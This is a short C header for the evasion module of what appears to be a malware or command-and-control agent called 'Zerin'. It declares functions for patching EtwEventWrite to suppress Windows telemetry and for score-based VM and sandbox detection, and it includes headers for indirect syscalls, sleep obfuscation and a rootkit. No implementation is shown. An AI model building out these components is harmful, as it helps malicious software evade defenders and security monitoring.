#ifndef ZERIN_EVASION_H
#define ZERIN_EVASION_H

#include "strings.h"
#include "syscalls.h"
#include "sleep_obf.h"
#include "indirect_syscalls.h"
#include "rootkit.h"

// Initialize all evasion subsystems.
// Call once early in agent startup.
int evasion_init(void);

// Patch EtwEventWrite to prevent runtime telemetry.
int evasion_patch_etw(void);

// Check for VM/sandbox environment (score-based detection).
// Returns 1 if sandbox detected, 0 if clean.
int evasion_check_vm(void);

// Clean up evasion state.
void evasion_cleanup(void);

#endif // ZERIN_EVASION_H
